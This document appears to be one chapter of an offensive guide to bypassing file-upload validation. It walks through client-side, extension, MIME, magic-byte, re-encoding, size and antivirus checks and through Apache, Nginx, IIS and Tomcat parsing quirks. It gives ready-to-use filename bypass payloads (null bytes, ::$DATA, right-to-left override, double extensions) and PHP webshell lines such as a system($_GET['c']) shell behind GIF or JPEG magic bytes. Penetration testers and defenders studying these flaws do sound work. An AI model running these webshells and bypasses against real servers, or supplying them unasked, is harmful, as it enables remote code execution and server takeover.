# Validation Layers & Bypasses

Uploads are gated by a *stack* of checks. Each is defeatable; the art is knowing which
one is running and attacking it specifically. This file walks every layer in the order a
server typically applies them, with the concrete bypass for each, then the
server-parsing quirks (Apache/Nginx/IIS) that turn a "safe" stored file into code.

Legend: `‹…›` placeholder · `▸` technique · `⚑` quirk · `★` high-signal.

---

## Probe each layer independently (do this first)

Decouple the four things you control and change **one at a time**:

| Knob | How to vary | What it reveals |
|------|-------------|-----------------|
| **Filename / extension** | `filename="x.php"` → `x.jpg`, `x.php.jpg`, `x.pHp`, `x.php%00.jpg` | extension check: blocklist vs allowlist, recursion, truncation |
| **Declared Content-Type** | multipart part header `Content-Type:` | whether the request MIME is trusted |
| **Magic bytes (first bytes)** | prepend `GIF89a;` / `\xFF\xD8\xFF` | whether a signature/`finfo` check runs |
| **Body / dimensions** | real image vs garbage; huge `width`/`height` | `getimagesize`, re-encode, pixel limits |

Send a baseline that *should* pass (a real `.jpg`) and one that *should* fail (a `.php`),
then flip knobs until the fail passes. The knob that unlocks it is the only layer you
must beat.

---

## Layer 1 — Client-side (JavaScript) validation

**What it checks:** extension/size/MIME/dimensions in the browser before POST.
**Bypass ★:** it never reaches an attacker. Intercept and modify the request after the JS
runs (Burp Repeater), or craft the multipart request from scratch. Also:
- The JS may validate one field (`<input>` accept) while the server reads another.
- A drag-drop/chunked uploader may expose a raw finalize endpoint with no checks.

---

## Layer 2 — Extension validation

### 2a. Blocklist (deny known-bad extensions) — leaky by design

**▸ Alternate executable extensions.** The blocklist rarely lists them all:
```
PHP :  .php .php2 .php3 .php4 .php5 .php7 .pht .phtml .phtm .phar .phps .pgif .inc .phpt
ASP :  .asp .aspx .asa .asax .ascx .ashx .asmx .cer .config .soap  (IIS)
JSP :  .jsp .jspx .jspf .jsw .jsv .jtml
Perl:  .pl .pm .cgi .lib        ColdFusion: .cfm .cfml .cfc .dbm
```
⚑ `.phps`/`.phpt` often render source, not execute — prefer `.phar .pht .phtml .php5 .php7`.

**▸ Case variation.** Blocklist matches lowercase only; Windows/macOS FS and many handlers
are case-insensitive. `shell.pHp`, `shell.PHtml`, `shell.pHP5`.

**▸ Double / reverse-double extension.** `shell.php.jpg` (bypasses a check on the *last*
extension; Apache `mod_mime` may still run it as PHP — see quirks) and `shell.jpg.php`.

**▸ Null-byte truncation.** Old PHP/`pathinfo()` stops at `\x00`: `shell.php%00.jpg`,
`shell.php\x00.jpg`. ⚑ Mostly PHP < 5.3.4 / C-based stacks; still alive in CTFs and legacy.

**▸ Trailing chars.** `shell.php.` · `shell.php ` (space) · `shell.php%20` ·
`shell.php%0d%0a.jpg` · `shell.php/` · `shell.php.\` — stripped/ignored by the FS after
the check. Windows drops trailing dots/spaces so `shell.php....` → `shell.php`.

**▸ Non-recursive strip.** If the server deletes `.php` *once*, `shell.pphphp` →
`shell.php`; `shell.p.phphp` → `shell.php`.

**▸ NTFS ADS / `::$DATA`.** IIS/Windows: `shell.asp::$DATA` writes `shell.asp`;
`shell.aspx::$DATA`, `shell.php::$DATA`. `shell.asp:.jpg` creates an empty `.asp` via an
alternate stream; `shell.asp::$DATA.` tricks can yield a non-empty file.

**▸ Separator / semicolon tricks.** IIS<7.0 `shell.asp;.jpg` executes as ASP. Apache
`shell.php;.jpg` on some configs. `shell.asp;1.jpg`.

**▸ Right-to-left override (RLO).** `shell.%E2%80%AEphp.jpg` renders/handles with the
extension swapped — looks like `…gpj.php`.

**▸ URL / double URL / unicode-dot encoding.** `shell%2Ephp`, `shell%252Ephp`, and
overlong/multibyte dots `%c0%2e`, `%e0%80%ae`, `%c0%ae` that normalize to `.`.

### 2b. Allowlist (only permit e.g. jpg/png/gif) — tighter, still beatable

- Combine with a **config-file upload** (`.htaccess`/`.user.ini`/`web.config`) to make an
  *allowed* extension execute as PHP/ASP (`04`). The config file itself may not be on the
  allowlist → that's the bug.
- A **double extension** can satisfy the allowlist on the last ext while a server quirk
  runs an earlier one (`shell.php.jpg` under vulnerable Apache `AddHandler`).
- **Parser-RCE/XSS types that are "allowed":** `.svg` (XSS/XXE/SSRF), `.html`/`.xhtml`
  (XSS), image formats that hit a vulnerable converter (`07`).

---

## Layer 3 — Content-Type / MIME validation

**What it checks:** the multipart part's `Content-Type` (or the top-level request type).
**Bypass:**
- **Spoof an allowed MIME** onto your script: part header `Content-Type: image/jpeg` for
  `shell.php`. ★ Works whenever the server trusts the request-supplied MIME.
- **Duplicate the header** — send `Content-Type` twice (one banned, one allowed); some
  parsers take the first, the validator the last (or vice-versa).
- Try the full allowed set: `image/gif image/png image/jpeg`; and for blocklists,
  dodge `application/x-php application/x-httpd-php text/x-php application/octet-stream`.
⚑ Server-side MIME *re-detection* (`finfo`, `mime_content_type`, Python `python-magic`)
reads the **bytes**, not the header — beat that with magic bytes (Layer 4), not a header.

---

## Layer 4 — Magic-byte / signature validation

**What it checks:** the first bytes match an allowed type's signature, or
`getimagesize()`/`finfo` can parse it as an image.
**Bypass ★:** prepend a valid signature, then your payload (works because the
interpreter ignores leading non-code / the comment):
```
GIF89a;<?php system($_GET['c']); ?>            # GIF magic, still valid PHP
\xFF\xD8\xFF\xE0<?php system($_GET['c']); ?>   # JPEG SOI+APP0
\x89PNG\r\n\x1a\n …<?php … ?>                   # PNG
```
Magic-byte table and minimal valid headers: `09`.
- To pass `getimagesize()` you need *real* dimensions → use an actual image and append or
  embed the code (EXIF/comment/trailing data), see below and `04`.
- `finfo`/`python-magic` can be satisfied by a real header while the trailing bytes carry
  the payload (polyglot).

---

## Layer 5 — Image re-encoding / transformation (the strong defense)

**What it does:** the server decodes your image and **re-encodes** it (resize, strip
metadata, convert format). This destroys appended code, EXIF payloads, and most
polyglots because the output is freshly generated pixels.
**Bypass:**
- **Survive re-compression** by hiding bytes where the encoder preserves them:
  - PNG **`PLTE`/`tEXt`/`iTXt` chunk** payloads (`createPNGwithPLTE.php`).
  - **Bulletproof JPEG** crafted so a specific resize keeps your bytes
    (`createBulletproofJPG.py`).
  - GIF **global color table** payloads (`createGIFwithGlobalColorTable.php`).
  (All three are classic generators — see `09`.) ⚑ They are fragile: they target a
  *specific* resize ratio/library. Fingerprint the processor first.
- **Pivot off the image entirely:** if everything is re-encoded, go for `.htaccess`/
  config upload, SVG (not re-encoded like raster), parser-RCE in the *re-encoder itself*
  (ImageMagick/Ghostscript — the thing doing the re-encoding is your target, `07`), or a
  different content type the allowlist still accepts.

---

## Layer 6 — Size, name length, and count limits

- **Size:** a hard max can be dodged for DoS by a decompression bomb (tiny → huge) or by
  a payload that fits (shells are < 100 bytes). A *minimum* size can be padded.
- **Name length:** servers that truncate long names can be steered to drop a trailing
  `.jpg` and leave `.php`. Over-long names can also crash naive handlers.
- **Count / rate:** relevant for race-condition exploitation (`06`) — you often need to
  upload and fetch in a tight loop.

---

## Layer 7 — Antivirus / content scanning

- **EICAR** (`X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`) tells
  you whether AV runs and whether it blocks before or after storage (race window, `06`).
- AV rarely flags webshells, SVG-XSS, polyglots, pixel-flood images, or parser exploits —
  a passing scan is not safety.

---

## Server-parsing quirks (why a "safe" stored file still executes)

### Apache / `mod_php`

- **`mod_mime` multi-extension ★.** Apache assigns a handler by *any* recognized
  extension in the name, not just the last. With `AddHandler application/x-httpd-php .php`
  (common on old configs), **`shell.php.jpg` executes as PHP** because `.php` is present.
  `AddType`/`AddHandler` differences matter; `AddHandler` is the dangerous one here.
- **`.htaccess` override ★.** If `AllowOverride` permits it, an uploaded `.htaccess` can
  `AddType application/x-httpd-php .‹ext›` / `SetHandler application/x-httpd-php`, making
  any extension you choose run as PHP (`04`).
- Trailing-dot/space names resolve to the base name on many setups.

### Nginx (usually with PHP-FPM)

- **Misconfigured `location ~ \.php$` + `SCRIPT_FILENAME` ★.** The historic
  `cgi.fix_pathinfo=1` bug: requesting `/uploads/img.jpg/x.php` makes FPM execute
  `img.jpg` as PHP (path-info splitting). Also `/uploads/img.jpg%00.php` on old stacks.
- Nginx itself doesn't run PHP — execution depends on the `fastcgi_param
  SCRIPT_FILENAME` pattern. A greedy regex that matches `.php` anywhere is exploitable.

### IIS / ASP(.NET)

- **`;` truncation ★ (IIS < 7.0 classic).** `shell.asp;.jpg` runs as ASP.
- **`::$DATA`** alternate data stream serves/executes the base file.
- **`web.config` upload ★** adds a handler mapping or, for classic ASP, inlines ASP that
  IIS executes when the directory's `web.config` is read (`04`).
- IIS char conversion of `"`→`.`, `<`→`*`, `>`→`?` in some contexts.

### Tomcat / JBoss / app servers

- A `.jsp` in a served directory executes; a `.war` deployed via the manager app unpacks
  to a new context (`04`). `.jspx`/`.jspf` variants.

> ⚑ Before declaring an extension "inert", confirm *how the specific server maps it*.
> The same `shell.php.jpg` is dead on Nginx+FPM-with-strict-regex and live on Apache with
> `AddHandler`. Fingerprint the stack (`Server` header, error pages, `/server-status`,
> known paths) and pick the quirk that applies.
